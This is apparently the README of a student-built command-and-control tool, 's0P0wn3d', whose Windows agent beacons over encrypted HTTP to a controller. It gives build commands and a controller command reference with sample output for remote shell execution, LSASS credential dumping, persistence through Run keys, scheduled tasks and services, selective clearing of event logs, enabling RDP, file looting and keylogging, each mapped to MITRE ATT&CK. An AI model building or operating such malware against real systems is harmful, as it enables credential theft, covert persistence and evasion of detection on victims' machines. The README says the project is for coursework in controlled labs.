# s0P0wn3d

C2 (Command & Control) tool written in C. Agent targets Windows, controller runs on any platform.

## Architecture

```
┌────────────────┐         HTTP/8080          ┌────────────────┐
│   Controller   │◄──────────────────────────►│     Agent      │
│  (Linux/macOS) │   RSA-2048 + AES-256-CBC   │   (Windows)    │
└────────────────┘                            └────────────────┘
     CLI input                                   beacon loop
     session mgmt                                shell, creds,
     dump storage                                persist, loot,
                                                 keylog, rdp...
```

**Protocol flow:**
1. Agent → `GET /key` → receives RSA-2048 public key (base64)
2. Agent → `POST /handshake` → sends AES-256 session key (RSA encrypted)
3. Agent → `GET /ping` → receives encrypted command (AES-256-CBC)
4. Agent → `POST /result` → sends encrypted output
5. Agent → `POST /dump` → sends encrypted LSASS memory dump

## Milestones

| Milestone | Description | MITRE ATT&CK |
|-----------|-------------|---------------|
| M0 | HTTP heartbeat, cJSON, basic beacon | T1071.001 |
| M1 | Persistent cmd.exe shell, session management | T1059.003 |
| M2 | RSA-2048 OAEP key exchange + AES-256-CBC encryption | T1573 |
| M3 | LSASS memory dump (credential extraction) | T1003.001 |
| M4 | Registry Run key, Scheduled Task, Watchdog service, Event log cleaning | T1547.001, T1053.005, T1543.003, T1070.004 |
| M5 | RDP control, file discovery, keylogger | T1021.001, T1083, T1005, T1056.001 |

## Project Structure

```
s0p0wn3d/
├── agent/
│   ├── main.c          Entry point, beacon loop, command dispatcher
│   ├── shell.c/.h      Persistent cmd.exe /k session (pipes)
│   ├── memdump.c/.h    LSASS process memory dump (ReadProcessMemory)
│   ├── persist.c/.h    Registry Run key + Scheduled Task
│   ├── stealth.c/.h    Event log cleaning (PowerShell)
│   ├── rdp.c/.h        RDP enable/disable (registry + firewall)
│   ├── loot.c/.h       Recursive file discovery
│   └── keylog.c/.h     Low-level keyboard hook (SetWindowsHookEx)
├── controller/
│   ├── main.c          HTTP server, CLI, crypto, dump reception
│   └── session.c/.h    Session table management
├── shared/
│   ├── protocol.h      Constants, endpoints, command definitions
│   ├── http.c/.h       Minimal HTTP client/server
│   ├── crypto.c/.h     RSA-2048 OAEP + AES-256-CBC (OpenSSL 3)
│   └── cJSON.c/.h      JSON parser (cJSON v1.7.17)
└── Makefile
```

## Prerequisites

### Controller (Linux / macOS)

```bash
# macOS
brew install openssl@3

# Debian/Ubuntu
sudo apt install libssl-dev
```

### Agent (Windows — build on the target or cross-compile)

**Option A — Build directly on Windows with MSYS2:**

```bash
# Install MSYS2 from https://www.msys2.org
# Open "MSYS2 MINGW64" terminal, then:
pacman -S mingw-w64-x86_64-gcc mingw-w64-x86_64-openssl
```

**Option B — Cross-compile from Linux:**

```bash
# Debian/Ubuntu
sudo apt install gcc-mingw-w64-x86-64 libssl-dev
```

## Build

```bash
# Clone
git clone https://github.com/SmilyTheOne/s0p0wn3d.git
cd s0p0wn3d
git checkout dev

# Build controller (macOS/Linux)
make controller

# Build agent (on Windows/MSYS2 or cross-compile)
make agent

# Build both
make all
```

### Manual build (without Make)

**Controller (macOS with Homebrew OpenSSL):**

```bash
gcc -Wall -Wextra -std=c11 -I. \
    -I/opt/homebrew/opt/openssl@3/include \
    -O2 -o controller/s0p0wn3d_controller \
    controller/main.c controller/session.c \
    shared/http.c shared/crypto.c shared/cJSON.c \
    -lpthread -L/opt/homebrew/opt/openssl@3/lib -lssl -lcrypto
```

**Agent (Windows/MSYS2 MINGW64):**

```bash
gcc -Wall -Wextra -std=c11 -I. -O2 \
    -o agent/s0p0wn3d_agent.exe \
    agent/main.c agent/shell.c agent/memdump.c \
    agent/persist.c agent/stealth.c agent/rdp.c \
    agent/loot.c agent/keylog.c \
    shared/http.c shared/crypto.c shared/cJSON.c \
    -lws2_32 -lwinmm -lole32 -ladvapi32 -lssl -lcrypto
```

## Usage

### 1. Start the controller

```bash
./controller/s0p0wn3d_controller
```

```
[controller] ═══════════════════════════════════════════
[controller]  s0P0wn3d C2 Server
[controller] ═══════════════════════════════════════════
[controller] listening on 0.0.0.0:8080
[controller] RSA-2048 key pair generated
s0p0wn3d>
```

### 2. Deploy and run the agent on Windows

Copy `s0p0wn3d_agent.exe` to the target machine and execute it.
The agent will automatically:
- Connect to the controller at `127.0.0.1:8080` (configurable in `protocol.h`)
- Perform the RSA/AES handshake
- Start the beacon loop (polls every 5 seconds)

### 3. Controller commands

Once an agent connects, use the CLI to send commands:

#### Shell

| Command | Description |
|---------|-------------|
| `<any text>` | Execute as a shell command (cmd.exe) |
| `shell_stop` | Stop the persistent shell session |

```
s0p0wn3d> whoami
[controller] queued: shell "whoami" (seq 1)
  └─ Output: desktop-abc\admin
```

#### Reconnaissance

| Command | Description |
|---------|-------------|
| `info` | Get system info (user, OS, PID, persistence status) |
| `loot` | Scan `C:\Users` for interesting files |
| `loot C:\Projects` | Scan a specific directory |

```
s0p0wn3d> info
  └─ user: admin
     os: Windows 10.0 (build 19045)
     pid: 4832
     persist: runkey+task

s0p0wn3d> loot
  └─ C:\Users\admin\Documents\passwords.kdbx (2048 bytes)
     C:\Users\admin\.ssh\id_rsa.pem (1679 bytes)
     --- 2 files found ---
```

#### Credential Access

| Command | Description |
|---------|-------------|
| `creds` | Dump LSASS process memory (requires admin/SYSTEM) |

```
s0p0wn3d> creds
  └─ creds: lsass dump sent (4521984 bytes)
[controller] dump saved: dumps/lsass_agent_20261129_1430.bin
```

Dumps are saved in the `dumps/` directory on the controller.

#### Persistence

| Command | Description |
|---------|-------------|
| `persist` | Enable persistence (Registry Run key + Scheduled Task) |
| `unpersist` | Remove all persistence mechanisms |
| `watchdog` | Install the watchdog service (auto-restart) |
| `watchdog_stop` | Uninstall the watchdog service |

```
s0p0wn3d> persist
  └─ persist: enabled (runkey + scheduled task)

s0p0wn3d> unpersist
  └─ unpersist: removed (runkey + task)
```

#### Stealth

| Command | Description |
|---------|-------------|
| `clean_logs` | Remove detection artifacts from Windows Event Logs |

Targeted Event IDs:
- Security 4688 (Process Creation)
- Security 4697 (Service Installed)
- System 7045 (Service Installed)
- Application 1000 (Application Error)

#### Lateral Movement

| Command | Description |
|---------|-------------|
| `rdp_on` | Enable Remote Desktop (registry + firewall rule) |
| `rdp_off` | Disable Remote Desktop |

```
s0p0wn3d> rdp_on
  └─ rdp: enabled (port 3389 open)
```

#### Keylogger

| Command | Description |
|---------|-------------|
| `keylog_start` | Start the keyboard hook |
| `keylog_stop` | Stop the keyboard hook |
| `keylog_read` | Retrieve captured keystrokes |

```
s0p0wn3d> keylog_start
  └─ keylog: started

s0p0wn3d> keylog_read
  └─ admin[TAB]P@ssw0rd123[ENTER]

s0p0wn3d> keylog_stop
  └─ keylog: stopped
```

#### Session Management

| Command | Description |
|---------|-------------|
| `sessions` | List all connected agents |
| `status` | Show RSA key and session key status |
| `help` | Show available commands |
| `quit` | Exit the controller |

## Configuration

Edit `shared/protocol.h` to change:

```c
#define C2_HOST       "127.0.0.1"   // Controller IP
#define C2_PORT       8080          // Controller port
#define POLL_INTERVAL 5             // Beacon interval (seconds)
```

Rebuild after changing.

## MITRE ATT&CK Mapping

| Technique | ID | Implementation |
|-----------|----|----------------|
| Application Layer Protocol: Web | T1071.001 | HTTP beacon (GET/POST) |
| Command and Scripting Interpreter: Windows Command Shell | T1059.003 | Persistent cmd.exe /k |
| Encrypted Channel | T1573 | RSA-2048 OAEP + AES-256-CBC |
| OS Credential Dumping: LSASS Memory | T1003.001 | ReadProcessMemory on lsass.exe |
| Boot/Logon Autostart: Registry Run Keys | T1547.001 | HKCU Run key |
| Scheduled Task | T1053.005 | schtasks /Create /SC ONLOGON |
| Create or Modify System Process: Windows Service | T1543.003 | Watchdog service |
| Indicator Removal: Clear Windows Event Logs | T1070.004 | Selective event removal |
| Remote Services: Remote Desktop Protocol | T1021.001 | Registry + firewall |
| File and Directory Discovery | T1083 | Recursive file scan |
| Data from Local System | T1005 | Interesting file listing |
| Input Capture: Keylogging | T1056.001 | SetWindowsHookEx WH_KEYBOARD_LL |

## Disclaimer

This project is developed for educational purposes as part of an Epitech curriculum. It is intended for use in controlled lab environments only. Unauthorized use against systems you do not own or have explicit permission to test is illegal.
